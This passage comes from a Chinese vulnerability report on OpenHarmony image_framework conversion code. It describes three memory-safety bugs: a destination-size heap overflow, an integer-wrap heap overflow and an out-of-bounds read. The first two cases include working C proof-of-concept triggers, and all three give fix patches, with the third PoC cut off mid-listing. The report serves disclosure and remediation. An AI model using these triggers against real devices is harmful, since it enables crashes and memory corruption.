        "YUVConvert source buffer is null");
    YUVDataInfo yuvDataInfo = srcDataInfo.yuvDataInfo;
    int32_t width = srcDataInfo.imageSize.width;
    int32_t height = srcDataInfo.imageSize.height;
    if (destInfo.width == 0 || destInfo.height == 0) {
        destInfo.width = static_cast<uint32_t>(width);
        destInfo.height = static_cast<uint32_t>(height);
    }
    if (yuvDataInfo.yWidth == 0 || yuvDataInfo.yHeight == 0 || yuvDataInfo.uvWidth == 0 || yuvDataInfo.uvHeight == 0) {
        yuvDataInfo.yWidth = static_cast<uint32_t>(width);
        yuvDataInfo.yHeight = static_cast<uint32_t>(height);
        yuvDataInfo.uvWidth = static_cast<uint32_t>((width + 1) / NUM_2);
        yuvDataInfo.uvHeight = static_cast<uint32_t>((height + 1) / NUM_2);
    }
    YUVStrideInfo dstStrides;
    auto m = CreateMemory(destInfo.format, destInfo.allocType, {destInfo.width, destInfo.height}, dstStrides);
    CHECK_ERROR_RETURN_RET_LOG(m == nullptr, ERR_IMAGE_INVALID_PARAMETER, "YUVConvert create memory failed!");
    destInfo.context = m->extend.data;
    destInfo.yStride = dstStrides.yStride;
    destInfo.uvStride = dstStrides.uvStride;
    destInfo.yOffset = dstStrides.yOffset;
    destInfo.uvOffset = dstStrides.uvOffset;
    destInfo.buffer = reinterpret_cast<uint8_t *>(m->data.data);
    destInfo.bufferSize = GetBufferSizeByFormat(destInfo.format, {destInfo.width, destInfo.height});

    if (!yuvConvertFunction(srcDataInfo.buffer, yuvDataInfo, destInfo, srcDataInfo.colorSpace)) {
        IMAGE_LOGE("YUVConvert format convert failed!");
        m->Release();
        return IMAGE_RESULT_FORMAT_CONVERT_FAILED;
    }
    return SUCCESS;
}

uint32_t ImageFormatConvert::RGBConvert(const OHOS::Media::ConvertDataInfo &srcDataInfo,
                                        OHOS::Media::DestConvertInfo &destInfo)
{

```

### 2. 漏洞详细描述

YUVConvert 填充 yuvDataInfo（字段为 0 时取源 imageSize）后，用 `CreateMemory(destInfo.format, destInfo.allocType, {destInfo.width, destInfo.height}, ...)` 分配目标缓冲，只把 destInfo.width/height=1x1 传给分配器；随后 `yuvConvertFunction(...)` 走 ImageFormatConvertUtils::NV12P010ToNV12 → YuvP010ToYuv，其 `DestConvertParam destParam = {yDInfo.yWidth, yDInfo.yHeight}`（64x64）并以此计算目的 slice/stride，调用 SoftDecode 将 64×64 P010（6144 字节 NV12）写入 1×1 目标分配，造成堆越界写；ConvertImageFormat 入口仅校验源 bufferSize 与 dest format，未校验 destInfo 与 yuvDataInfo/源尺寸关系。同路径 YuvP010ToRGB10 与 RGBToYuvP010 等以源尺寸构造 destParam 的转换同样受影响。master 08b939bc 的 ConvertImageFormat/YUVConvert 仍无此校验。

**触发条件**：调用 ImageFormatConvert::ConvertImageFormat(ConvertDataInfo{buffer=12288B P010, bufferSize=12288, imageSize=64x64, pixelFormat=YCBCR_P010, yuvDataInfo{yWidth=64,yHeight=64,uvWidth=32,uvHeight=32,yStride=64,uvStride=64,uvOffset=4096}}, DestConvertInfo{width=1,height=1,format=NV12,allocType=0})。对照：dest 64x64 返回 0。

**影响路径**：ImageFormatConvert::ConvertImageFormat(const ConvertDataInfo&, DestConvertInfo&)（L354）→ YUVConvert（L279）→ NV12P010ToNV12 → YuvP010ToYuv（image_format_convert_utils.cpp:738）

### 3. PoC 源代码

```c
/* Real-library client for ImageFormatConvert::ConvertImageFormat P010->NV12
 * destination dimension mismatch (heap buffer overflow write).
 *
 * Target: real libimage_native.z.so
 *   OHOS::Media::ImageFormatConvert::ConvertImageFormat(
 *       const ConvertDataInfo& src, DestConvertInfo& dest)
 *   source PixelFormat::YCBCR_P010 64x64 -> destination PixelFormat::NV12
 *
 * YUVConvert allocates dest.buffer from dest.width x dest.height (1x1 here,
 * ~2 bytes) but YuvP010ToYuv builds DestConvertParam from yuvDataInfo.yWidth/
 * yHeight (64x64) and swscale writes the full NV12 frame (6144 bytes) into
 * the tiny allocation.
 *
 *   ./client <lib> control  -> dest 64x64, returns 0
 *   ./client <lib> trigger  -> dest 1x1 with 64x64 P010 source
 */
#include <dlfcn.h>
#include <cstdint>
#include <cstdio>
#include <cstring>
#include <vector>

struct Size {
    int32_t width;
    int32_t height;
};

struct YUVDataInfo {
    Size imageSize;
    uint32_t yWidth;
    uint32_t yHeight;
    uint32_t uvWidth;
    uint32_t uvHeight;
    uint32_t yStride;
    uint32_t uStride;
    uint32_t vStride;
    uint32_t uvStride;
    uint32_t yOffset;
    uint32_t uOffset;
    uint32_t vOffset;
    uint32_t uvOffset;
};

struct ConvertDataInfo {
    uint8_t* buffer;
    size_t bufferSize;
    Size imageSize;
    int32_t pixelFormat;
    int32_t colorSpace;
    YUVDataInfo yuvDataInfo;
    uint32_t stride;
};

struct YUVConvertColorSpaceDetails {
    uint8_t srcRange;
    uint8_t dstRange;
    int32_t srcYuvConversion;
    int32_t dstYuvConversion;
};

struct DestConvertInfo {
    uint32_t width;
    uint32_t height;
    int32_t format;
    int32_t allocType;
    uint8_t* buffer;
    uint32_t bufferSize;
    uint32_t yStride;
    uint32_t uvStride;
    uint32_t yOffset;
    uint32_t uvOffset;
    void* context;
    YUVConvertColorSpaceDetails yuvConvertCSDetails;
};

using ConvertFn = uint32_t (*)(const ConvertDataInfo&, DestConvertInfo&);

static const char* kSym =
    "_ZN4OHOS5Media18ImageFormatConvert18ConvertImageFormatERKNS0_15ConvertDataInfoERNS0_15DestConvertInfoE";

int main(int argc, char **argv)
{
    if (argc < 3) {
        fprintf(stderr, "usage: %s <lib> <control|trigger>\n", argv[0]);
        return 2;
    }
    const bool control = (strcmp(argv[2], "control") == 0);
    void *h = dlopen(argv[1], RTLD_NOW | RTLD_LOCAL);
    if (h == nullptr) {
        fprintf(stderr, "[run] dlopen failed: %s\n", dlerror());
        return 2;
    }
    auto fn = reinterpret_cast<ConvertFn>(dlsym(h, kSym));
    if (fn == nullptr) {
        fprintf(stderr, "[run] dlsym failed: %s\n", dlerror());
        return 2;
    }

    const uint32_t sw = 64, sh = 64;
    std::vector<uint8_t> src(sw * sh * 3, 0x40); /* P010: 2 bytes/sample -> 12288 */
    ConvertDataInfo info = {};
    info.buffer = src.data();
    info.bufferSize = src.size();
    info.imageSize = { static_cast<int32_t>(sw), static_cast<int32_t>(sh) };
    info.pixelFormat = 11; /* PixelFormat::YCBCR_P010 */
    info.colorSpace = 2;   /* ColorSpace::SRGB */
    info.yuvDataInfo.imageSize = { static_cast<int32_t>(sw), static_cast<int32_t>(sh) };
    info.yuvDataInfo.yWidth = sw;
    info.yuvDataInfo.yHeight = sh;
    info.yuvDataInfo.uvWidth = (sw + 1) / 2;
    info.yuvDataInfo.uvHeight = (sh + 1) / 2;
    info.yuvDataInfo.yStride = sw;
    info.yuvDataInfo.uvStride = sw;
    info.yuvDataInfo.yOffset = 0;
    info.yuvDataInfo.uvOffset = sw * sh;

    DestConvertInfo dest = {};
    dest.width = control ? sw : 1;
    dest.height = control ? sh : 1;
    dest.format = 9; /* PixelFormat::NV12 */
    dest.allocType = 0;
    fprintf(stderr, "[run] %s ConvertImageFormat src=64x64 P010 dest=%ux%u NV12\n",
        control ? "control" : "trigger", dest.width, dest.height);
    fflush(stderr);
    uint32_t ret = fn(info, dest);
    fprintf(stderr, "[run] returned %u dest.buffer=%p dest.bufferSize=%u\n", ret,
        static_cast<void*>(dest.buffer), dest.bufferSize);
    fflush(stderr);
    return 0;
}

```

**PoC 使用方法**：
['bash tools/harness/repro/image_convert_dest_size_mismatch_p010/run.sh      # 真库 trigger SIGSEGV exit 139; control exit 0', 'bash tools/harness/repro/image_convert_dest_size_mismatch_p010/run_gdb.sh  # gdb：libohosffmpeg 0x669e7f = swscale slice.c:393 (sws_freeContext)']

### 4. 影响分析

**影响的代码模块**：foundation/multimedia/image_framework

**影响的功能模块**：foundation/multimedia/image_framework · frameworks/innerkitsimpl/converter/src

**影响的 OpenHarmony 版本分支**：

**分支判定（严格口径，仅计 branch_evidence）**
- v4.1: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v5.0: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v5.1: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v6.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v7.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- master: 🔴 affected（运行实证：验证基线 08b939bce6fc 上运行复现；证据见第 3 节）

（本案例 6 分支：affected 3 = 运行实证 1 + 符号探测 2；not_affected 3；unknown 0）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: ？ 无上游版本信息，无法预测
- [预测] v5.0: ？ 无上游版本信息，无法预测
- [预测] v5.1: ？ 无上游版本信息，无法预测
- [预测] v6.0: ？ 无上游版本信息，无法预测
- [预测] v7.0: ？ 无上游版本信息，无法预测
- [预测] master: ？ 无上游版本信息，无法预测

### 5. 修复建议

在 ConvertImageFormat(ConvertDataInfo,DestConvertInfo) 入口补齐目标尺寸约定：destInfo.width/height 为 0 时按源 imageSize 填充，非 0 且小于/不等于源尺寸时拒绝（或让 YuvP010ToYuv/YuvP010ToRGB10/RGBToYuvP010 统一用 destInfo.width/height 构造 DestConvertParam 并保证分配尺寸一致）。补丁见 cases/image_convert_dest_size_mismatch_p010/patch.diff（镜像 patches/image_convert_dest_size_mismatch_p010.patch）。

**修复补丁**（`patch.diff`）：
```diff
--- a/foundation/multimedia/image_framework/frameworks/innerkitsimpl/converter/src/image_format_convert.cpp
+++ b/foundation/multimedia/image_framework/frameworks/innerkitsimpl/converter/src/image_format_convert.cpp
@@ -361,6 +361,16 @@
         IMAGE_LOGE("destination format is not support or invalid");
         return ERR_IMAGE_INVALID_PARAMETER;
     }
+    if (destInfo.width == 0 || destInfo.height == 0) {
+        destInfo.width = static_cast<uint32_t>(srcDataInfo.imageSize.width);
+        destInfo.height = static_cast<uint32_t>(srcDataInfo.imageSize.height);
+    }
+    if (destInfo.width != static_cast<uint32_t>(srcDataInfo.imageSize.width) ||
+        destInfo.height != static_cast<uint32_t>(srcDataInfo.imageSize.height)) {
+        IMAGE_LOGE("destination size mismatch: %{public}u x %{public}u vs %{public}d x %{public}d",
+            destInfo.width, destInfo.height, srcDataInfo.imageSize.width, srcDataInfo.imageSize.height);
+        return ERR_IMAGE_INVALID_PARAMETER;
+    }
     if (IsYUVConvert(srcDataInfo.pixelFormat)) {
         return YUVConvert(srcDataInfo, destInfo);
     }

```

---

## image-framework-p010-budget-wrap

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | foundation/multimedia/image_framework |
| 源码文件 | foundation/multimedia/image_framework/frameworks/innerkitsimpl/converter/src/image_format_convert_utils.cpp:753-803（YuvP010ToYuv：L769 分支、L770-771 预算、L772 检查、L777 分配、L782 调用） |
| 关键行号 | [159, 803] |
| CVE 编号 | （新发现） |
| CWE 分类 | CWE-190, CWE-787 |

> 源码片段（`foundation/multimedia/image_framework/frameworks/innerkitsimpl/converter/src/image_format_convert_utils.cpp:753-803（YuvP010ToYuv：L769 分支、L770-771 预算、L772 检查、L777 分配、L782 调用）` 关键行号 [159, 803]，摘自案例目录 `source_snippet.txt`）：

```c
    destParam.format = dstFormat;
    if (!YuvP010ToYuvParam(yDInfo, srcParam, destParam, destInfo)) {
        IMAGE_LOGE("yuv conversion to yuv failed!");
        return false;
    }
    if (srcParam.format == PixelFormat::YCRCB_P010) {
        size_t midBufferSize = static_cast<size_t>((yDInfo.uvOffset + yDInfo.uvStride * yDInfo.uvHeight) * TWO_SLICES);
        if (midBufferSize == 0 || midBufferSize > PIXEL_MAP_MAX_RAM_SIZE) {
            IMAGE_LOGE("Invalid destination buffer size is 0!");
            return false;
        }
        uint8_t *midBuffer = nullptr;
        midBuffer = new(std::nothrow) uint8_t[midBufferSize]();
        if (midBuffer == nullptr) {
            IMAGE_LOGE("Apply space for dest buffer failed!");
            return false;
        }
        NV12P010ToNV21P010SoftDecode(srcParam.slice[0], yDInfo, midBuffer);
        SrcConvertParam midParam = {yDInfo.yWidth, yDInfo.yHeight};
        midParam.format = srcFormat;
        midParam.buffer = midBuffer;
        midParam.slice[0] = midParam.buffer + yDInfo.yOffset;
        midParam.slice[1] = midParam.buffer + yDInfo.uvOffset * TWO_SLICES;
        midParam.stride[0] = static_cast<int>(yDInfo.yStride) * TWO_SLICES;
        midParam.stride[1] = static_cast<int>(yDInfo.uvStride) * TWO_SLICES;
        if (!SoftDecode(midParam, destParam)) {
            IMAGE_LOGE("yuv manual conversion to yuv failed!");
            delete[] midBuffer;
            return false;
        }
        delete[] midBuffer;
        return true;
    }
    if (!SoftDecode(srcParam, destParam)) {
        IMAGE_LOGE("yuv manual conversion to yuv failed!");
        return false;
    }
    return true;
}

static bool YuvP010ToYuvP010Param(const YUVDataInfo &yDInfo, SrcConvertParam &srcParam, DestConvertParam &destParam,
                                  DestConvertInfo &destInfo)
{
    srcParam.slice[0] = srcParam.buffer + yDInfo.yOffset;
    srcParam.slice[1] = srcParam.buffer + yDInfo.uvOffset * TWO_SLICES;

    srcParam.stride[0] = static_cast<int>(yDInfo.yStride) * TWO_SLICES;
    srcParam.stride[1] = static_cast<int>(yDInfo.uvStride) * TWO_SLICES;

    uint32_t dstyStride = 0;
    uint32_t dstuvStride = 0;
    if (destInfo.allocType == AllocatorType::DMA_ALLOC) {
        dstyStride = destInfo.yStride;
        dstuvStride = destInfo.uvStride;
        destParam.slice[0] = destInfo.buffer + destInfo.yOffset;
        destParam.slice[1] = destInfo.buffer + destInfo.uvOffset * TWO_SLICES;
    } else {
        dstyStride = destParam.width;
        dstuvStride = (destParam.width % EVEN_ODD_DIVISOR == 0) ?

```

### 2. 漏洞详细描述

YuvP010ToYuv 在 srcParam.format == YCRCB_P010 分支用 (static_cast<size_t>(yDInfo.uvOffset) + static_cast<size_t>(yDInfo.uvStride) * yDInfo.uvHeight) * TWO_SLICES 计算中间缓冲区大小（L770-771）。uvStride、uvHeight、uvOffset 均为 uint32 元数据字段：当 uvStride=0x80000001、uvHeight=0xFFFFFFFE、uvOffset=3 时，64 位无符号乘积与乘 2 回绕为 2（3 + (2^31+1)(2^32-2) = 2^63+1，×2 = 2^64+2 ≡ 2），midBufferSize=2 因而不满足 ==0 或 >600MB 的检查；L777 new(std::nothrow) uint8_t[2]() 成功分配 2 字节；L782 调用 NV12P010ToNV21P010SoftDecode，其 L166-168 第一循环 for (i=0; i<uvOffset(3); ++i) dst[i]=src[i] 以 uint16_t 写 dst[0..2]，在 i=1 即写出 2 字节堆块（WRITE of size 2）。L172-173 第二循环还会按 dst_vu=dst+uvOffset 再越界写。YuvP010ToRGB10（L318-330）使用完全相同的预算表达式与调用。上游修复 abcf51c4 增加 CheckP010IntermediateBudget（但初版仍用 size_t 乘法），dbbfec05 改为 uint64 样本数比较并另加 uvSamples 一致性守卫后才闭合。

**触发条件**：源格式 YCRCB_P010、目标 NV12（NV21 同路径）；YUVDataInfo{yWidth=2, yHeight=2, yStride=2, uvWidth=1, uvStride=UINT32_MAX/2+2 (0x80000001), uvHeight=UINT32_MAX-1 (0xFFFFFFFE), uvOffset=3}；srcBuffer 至少 6 字节有效（PoC 用 64 字节）使源读取不先崩；预算回绕为 2 字节后，NV12P010ToNV21P010SoftDecode 在 dst[1]（偏移 2..3）越界写。对照几何 uvStride=2,uvHeight=1,uvOffset=4 得到 midBufferSize=12，正常返回。

**影响路径**：ImageFormatConvertUtils::NV21P010ToNV12 / NV21P010ToNV21（映射表 image_format_convert.cpp:164）→ YuvP010ToYuv（L753）→ L770-771 计算 midBufferSize → L777 new uint8_t[] → L782 NV12P010ToNV21P010SoftDecode（RGB 目标走 YuvP010ToRGB10 L301-330，同形）

### 3. PoC 源代码

```c
/* Reproduction driver for the image_framework P010 intermediate-buffer budget wrap
 * (CWE-190 -> CWE-787, heap-buffer-overflow write).
 *
 * Case: image_framework_p010_budget_wrap
 * Defect: foundation/multimedia/image_framework/frameworks/innerkitsimpl/converter/src/
 *   image_format_convert_utils.cpp (本地 2026-12-10 01:22 检出，修复前)
 *   L770-771: midBufferSize = (size_t(uvOffset) + size_t(uvStride) * uvHeight) * TWO_SLICES;
 *             with uvStride=0x80000001, uvHeight=0xFFFFFFFE, uvOffset=3 the 64-bit product
 *             wraps to 3 + (2^31+1)(2^32-2) = 2^63+1, times 2 -> 2 (mod 2^64).
 *   L772:     == 0 / > 600MB check passes because midBufferSize == 2.
 *   L777:     new(std::nothrow) uint8_t[midBufferSize]() allocates a 2-byte heap block.
 *   L782 -> L166-168: NV12P010ToNV21P010SoftDecode writes dst[i] = src[i] for i < uvOffset
 *             (= 3) as uint16_t -> dst[1] at offset 2..3 overflows the 2-byte block.
 *   L318-330: YuvP010ToRGB10 has the same budget expression and swap call.
 *
 * Upstream fix: abcf51c4 (2026-12-10 18:38) + dbbfec05 (2026-12-10 19:11), present in
 * gitcode master 08b939bc (CheckP010IntermediateBudget + uvSamples guard).
 *
 * Build: bash tools/harness/repro/image_p010/build.sh [control]
 */
#include "shim.h"

#include <cstring>

namespace OHOS {
namespace Media {

/* SoftDecode (ffmpeg/libyuv backend) stand-in: the trigger aborts in the swap helper
 * before reaching it; the control path only checks that the function returns true. */
static bool SoftDecode(const SrcConvertParam &, const DestConvertParam &)
{
    return true;
}

#include "extracted.inc"

}  // namespace Media
}  // namespace OHOS

using namespace OHOS::Media;

static int run_case(bool control)
{
    alignas(16) uint8_t src[64];
    alignas(16) uint8_t dstBuf[64];
    (void)memset(src, 0x11, sizeof(src));
    (void)memset(dstBuf, 0, sizeof(dstBuf));

    YUVDataInfo info;
    info.imageSize = {2, 2};
    info.yWidth = 2;
    info.yHeight = 2;
    info.yStride = 2;
    info.uvWidth = 1;
    if (control) {
        info.uvStride = 2;
        info.uvHeight = 1;
        info.uvOffset = 4;
    } else {
        info.uvStride = (UINT32_MAX / 2) + 2;  /* 0x80000001 */
        info.uvHeight = UINT32_MAX - 1;        /* 0xFFFFFFFE */
        info.uvOffset = 3;                     /* 0x00000003 */
    }

    DestConvertInfo dest;
    dest.width = 2;
    dest.height = 2;
    dest.format = PixelFormat::NV12;
    dest.allocType = AllocatorType::SHARE_MEM_ALLOC;
    dest.buffer = dstBuf;
    dest.bufferSize = sizeof(dstBuf);

    const size_t wrapped =
        (static_cast<size_t>(info.uvOffset) + static_cast<size_t>(info.uvStride) * info.uvHeight) * TWO_SLICES;
    fprintf(stderr,
        "[run] %s uvStride=0x%08X uvHeight=0x%08X uvOffset=%u -> midBufferSize=%zu\n",
        control ? "control" : "trigger", info.uvStride, info.uvHeight, info.uvOffset, wrapped);
    fflush(stderr);

    bool ok = YuvP010ToYuv(src, info, PixelFormat::YCRCB_P010, dest, PixelFormat::NV12);
    fprintf(stderr, "[run] YuvP010ToYuv returned %s\n", ok ? "true" : "false");
    fflush(stderr);
    return ok ? 0 : 1;
}

int main(int argc, char **argv)
{
    const bool control = (argc > 1 && strcmp(argv[1], "control") == 0);
    return run_case(control);
}

```

**PoC 使用方法**：
['bash tools/harness/repro/image_p010/build.sh          # 等价 ASan trigger -> heap-buffer-overflow, exit 1', 'bash tools/harness/repro/image_p010/build.sh control  # 等价 control returned true, exit 0', 'bash tools/harness/repro/image_p010_real/run.sh       # 真库 trigger -> SIGSEGV (__libc_free), exit 139; control -> true, exit 0', 'bash tools/harness/repro/image_p010_real/run_gdb.sh   # 真库 gdb：__libc_free，返回地址 libimage_native 0xbcb59 = YuvP010ToYuv']

### 4. 影响分析

**影响的代码模块**：foundation/multimedia/image_framework

**影响的功能模块**：foundation/multimedia/image_framework · frameworks/innerkitsimpl/converter/src

**影响的 OpenHarmony 版本分支**：

**分支判定（严格口径，仅计 branch_evidence）**
- v4.1: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v5.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v5.1: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v6.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v7.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- master: ✅ fixed（分支实证：该分支基线已含修复）

（本案例 6 分支：affected 4 = 符号探测 4；not_affected 1；unknown 0）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: ？ 无上游版本信息，无法预测
- [预测] v5.0: ？ 无上游版本信息，无法预测
- [预测] v5.1: ？ 无上游版本信息，无法预测
- [预测] v6.0: ？ 无上游版本信息，无法预测
- [预测] v7.0: ？ 无上游版本信息，无法预测
- [预测] master: ？ 无上游版本信息，无法预测

### 5. 修复建议

按上游 abcf51c4/dbbfec05（master 08b939bc）修复：在 YCRCB_P010 中间缓冲分配前用 64 位无回绕算术校验样本数不超过预算（CheckP010IntermediateBudget：outerSamples = uint64(uvOffset) + uint64(uvStride)*uvHeight，与 PIXEL_MAP_MAX_RAM_SIZE/2 比较），并在 NV12P010ToNV21P010SoftDecode 入口校验 uvStride*uvHeight >= uvOffset/2 以拒绝不一致的 YUVDataInfo；YuvP010ToRGB10 与 YuvP010ToYuv 两处都要调用。见 cases/image_framework_p010_budget_wrap/patch.diff（镜像 patches/image_framework_p010_budget_wrap.patch）。

**修复补丁**（`patch.diff`）：
```diff
--- a/foundation/multimedia/image_framework/frameworks/innerkitsimpl/converter/src/image_format_convert_utils.cpp
+++ b/foundation/multimedia/image_framework/frameworks/innerkitsimpl/converter/src/image_format_convert_utils.cpp
@@ -158,6 +158,14 @@
 
 static bool NV12P010ToNV21P010SoftDecode(const uint8_t *srcBuffer, const YUVDataInfo &yDInfo, uint8_t *destBuffer)
 {
+    // The swap loops below are bounded by uvOffset, while the caller sizes the buffer from
+    // uvOffset + uvStride*uvHeight. Reject inconsistent plane metadata before writing past it.
+    uint64_t uvSamples = static_cast<uint64_t>(yDInfo.uvStride) * yDInfo.uvHeight;
+    bool invalidUvInfo = uvSamples < static_cast<uint64_t>(yDInfo.uvOffset) / TWO_SLICES;
+    if (invalidUvInfo) {
+        IMAGE_LOGE("uv plane size is smaller than the swap loop bound");
+        return false;
+    }
     const uint16_t *src = reinterpret_cast<const uint16_t *>(srcBuffer);
     uint16_t *dst = reinterpret_cast<uint16_t *>(destBuffer);
     const uint16_t *src_uv = src + yDInfo.uvOffset;
@@ -298,6 +306,25 @@
     return true;
 }
 
+static bool CheckP010IntermediateBudget(const YUVDataInfo &yDInfo)
+{
+    bool cond = ImageUtils::CheckMulOverflow<uint32_t>(yDInfo.yWidth, yDInfo.yHeight, STRIDES_PER_PLANE);
+    if (cond) {
+        IMAGE_LOGE("P010 intermediate buffer size overflow");
+        return false;
+    }
+    size_t nestedSize = static_cast<size_t>(yDInfo.yWidth) * yDInfo.yHeight * STRIDES_PER_PLANE;
+    uint64_t outerSamples = static_cast<uint64_t>(yDInfo.uvOffset) +
+        static_cast<uint64_t>(yDInfo.uvStride) * yDInfo.uvHeight;
+    bool tooLarge = outerSamples > PIXEL_MAP_MAX_RAM_SIZE / TWO_SLICES || nestedSize > PIXEL_MAP_MAX_RAM_SIZE ||
+        outerSamples > (PIXEL_MAP_MAX_RAM_SIZE - nestedSize) / TWO_SLICES;
+    if (tooLarge) {
+        IMAGE_LOGE("P010 conversion intermediate buffers exceed the heap budget");
+        return false;
+    }
+    return true;
+}
+
 static bool YuvP010ToRGB10(const uint8_t *srcBuffer, const YUVDataInfo &yDInfo, PixelFormat srcFormat,
     DestConvertInfo &destInfo, PixelFormat dstFormat)
 {
@@ -315,6 +342,9 @@
         return false;
     }
     if (srcParam.format == PixelFormat::YCRCB_P010) {
+        if (!CheckP010IntermediateBudget(yDInfo)) {
+            return false;
+        }
         size_t midBufferSize = (static_cast<size_t>(yDInfo.uvOffset) +
             static_cast<size_t>(yDInfo.uvStride) * yDInfo.uvHeight) * TWO_SLICES;
         if (midBufferSize == 0 || midBufferSize > PIXEL_MAP_MAX_RAM_SIZE) {
@@ -767,6 +797,9 @@
         return false;
     }
     if (srcParam.format == PixelFormat::YCRCB_P010) {
+        if (!CheckP010IntermediateBudget(yDInfo)) {
+            return false;
+        }
         size_t midBufferSize = (static_cast<size_t>(yDInfo.uvOffset) +
             static_cast<size_t>(yDInfo.uvStride) * yDInfo.uvHeight) * TWO_SLICES;
         if (midBufferSize == 0 || midBufferSize > PIXEL_MAP_MAX_RAM_SIZE) {

```

---

## image-p010-swap-bufsize-oob

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | foundation/multimedia/image_framework |
| 源码文件 | foundation/multimedia/image_framework/frameworks/innerkitsimpl/converter/src/image_format_convert_utils.cpp:372-393（SwapNV21P010：L374-375 midBufferSize，L387 memcpy_s 无 bufferSize 校验） |
| 关键行号 | [372, 393] |
| CVE 编号 | （新发现） |
| CWE 分类 | CWE-125 |

> 源码片段（`foundation/multimedia/image_framework/frameworks/innerkitsimpl/converter/src/image_format_convert_utils.cpp:372-393（SwapNV21P010：L374-375 midBufferSize，L387 memcpy_s 无 bufferSize 校验）` 关键行号 [372, 393]，摘自案例目录 `source_snippet.txt`）：

```c
    }
    return true;
}

static bool SwapNV21P010(DestConvertInfo &destInfo)
{
    size_t midBufferSize = (destInfo.yStride * destInfo.height +
                            destInfo.uvStride * ((destInfo.height + 1) / TWO_SLICES)) * TWO_SLICES;
    if (midBufferSize == 0 || midBufferSize > PIXEL_MAP_MAX_RAM_SIZE) {
        IMAGE_LOGE("Invalid destination buffer size calculation!");
        return false;
    }
    uint8_t *midBuffer = nullptr;
    midBuffer = new(std::nothrow) uint8_t[midBufferSize]();
    if (midBuffer == nullptr) {
        IMAGE_LOGE("apply space for dest buffer failed!");
        return false;
    }

    if (memcpy_s(midBuffer, midBufferSize, destInfo.buffer, midBufferSize) != 0) {
        IMAGE_LOGE("Failed to copy memory for YCRCB!");
        delete[] midBuffer;
        return false;
    }
    SrcConvertParam midParam = {destInfo.width, destInfo.height};
    DestConvertParam destParam = {destInfo.width, destInfo.height};

    midParam.slice[0] = midBuffer + destInfo.yOffset;
    midParam.slice[1] = midBuffer + destInfo.uvOffset * TWO_SLICES;
    midParam.stride[0] = static_cast<int>(destInfo.yStride) * TWO_SLICES;

```

### 2. 漏洞详细描述

SwapNV21P010(DestConvertInfo&)（L372）以 destInfo.yStride/destInfo.height/uvStride/height 计算 midBufferSize（L374-375：`(destInfo.yStride * destInfo.height + destInfo.uvStride * ((destInfo.height + 1) / TWO_SLICES)) * TWO_SLICES`），只判 ==0 或 > PIXEL_MAP_MAX_RAM_SIZE；L387 `memcpy_s(midBuffer, midBufferSize, destInfo.buffer, midBufferSize)` 按该值从 destInfo.buffer 读取，未核对 destInfo.bufferSize（也未检查 buffer 非空）。导出入口 RGBA1010102ToNV21P010 先用 RGBDataInfo 8×8 完成 RGBA1010102ToP010SoftDecode（仅写 192 字节），随后因 destInfo.format==YCRCB_P010 进入 SwapNV21P010；当调用方 destInfo.width/height=64×64、yStride=uvStride=64、bufferSize=192 时 midBufferSize=12288，memcpy_s 读取 12288 字节越过目标缓冲/映射边界。v5.0/v5.1/v6.0 的 SwapNV21P010 改用 width/height 计算 midBufferSize=(w*h + 2*ceil(w/2)*ceil(h/2))*2，同样不校验 bufferSize，相同 dest 64×64 参数下同样越界读。master ec5bd934 在 SwapNV21P010 中新增 buffer==nullptr 与 (allocType != DMA_ALLOC && bufferSize < midBufferSize) 检查并将乘法提升到 size_t。

**触发条件**：调用 ImageFormatConvertUtils::RGBA1010102ToNV21P010(src=8×8 RGBA_1010102 256B, RGBDataInfo{8,8,32}, DestConvertInfo{width=64,height=64,format=YCRCB_P010,allocType=0,buffer=页首可读写页,bufferSize=192,yStride=64,uvStride=64}, SRGB)。对照：destInfo 8×8、yStride=uvStride=8、bufferSize=192 时 midBufferSize=192，返回 true、control_exit=0。

**影响路径**：ImageFormatConvertUtils::RGBA1010102ToNV21P010（→ RGBToYuvP010 → RGBA1010102ToP010SoftDecode → SwapNV21P010 L372-393，L387 memcpy_s）

### 3. PoC 源代码

```c
/* Real-library client for ImageFormatConvertUtils::RGBA1010102ToNV21P010
 * SwapNV21P010 destination buffer-size mismatch (out-of-bounds read).
 *
 * Target: real libimage_native.z.so
 *   OHOS::Media::ImageFormatConvertUtils::RGBA1010102ToNV21P010(
 *       const uint8_t* srcBuffer, const RGBDataInfo& rgbInfo,
 *       DestConvertInfo& destInfo, ColorSpace)
 *   symbol _ZN4OHOS5Media23ImageFormatConvertUtils21RGBA1010102ToNV21P010EPKhRKNS0_11RGBDataInfoERNS0_15DestConvertInfoENS0_10ColorSpaceE
 *
 * RGB10ToYuvP010 -> RGBA1010102ToP010SoftDecode -> SwapNV21P010 computes
 *   midBufferSize = (destInfo.yStride * destInfo.height +
 *                    destInfo.uvStride * ((destInfo.height + 1) / 2)) * 2;
 * without checking it against destInfo.bufferSize, then copies midBufferSize
 * bytes from destInfo.buffer.  The caller supplies yStride=512 with an 8x8
 * frame (bufferSize=192): midBufferSize becomes 8256, and memcpy_s reads past
 * the destination buffer into the following guard page.
 *
 *   ./client <lib> control -> 8x8, yStride=8, bufferSize=192 (equal), exit 0
 *   ./client <lib> trigger -> 8x8, yStride=512, bufferSize=192, SIGSEGV
 */
#define _GNU_SOURCE
#include <dlfcn.h>
#include <sys/mman.h>
#include <unistd.h>
#include <cstdint>
#include <cstdio>
#include <cstring>
#include <cstdlib>
#include <vector>

struct RGBDataInfo {
    int32_t width;
    int32_t height;
    uint32_t stride;
};

struct YUVConvertColorSpaceDetails {
    uint8_t srcRange;
    uint8_t dstRange;
    int32_t srcYuvConversion;
    int32_t dstYuvConversion;
};

struct DestConvertInfo {
    uint32_t width;
    uint32_t height;
    int32_t format;
    int32_t allocType;
    uint8_t *buffer;
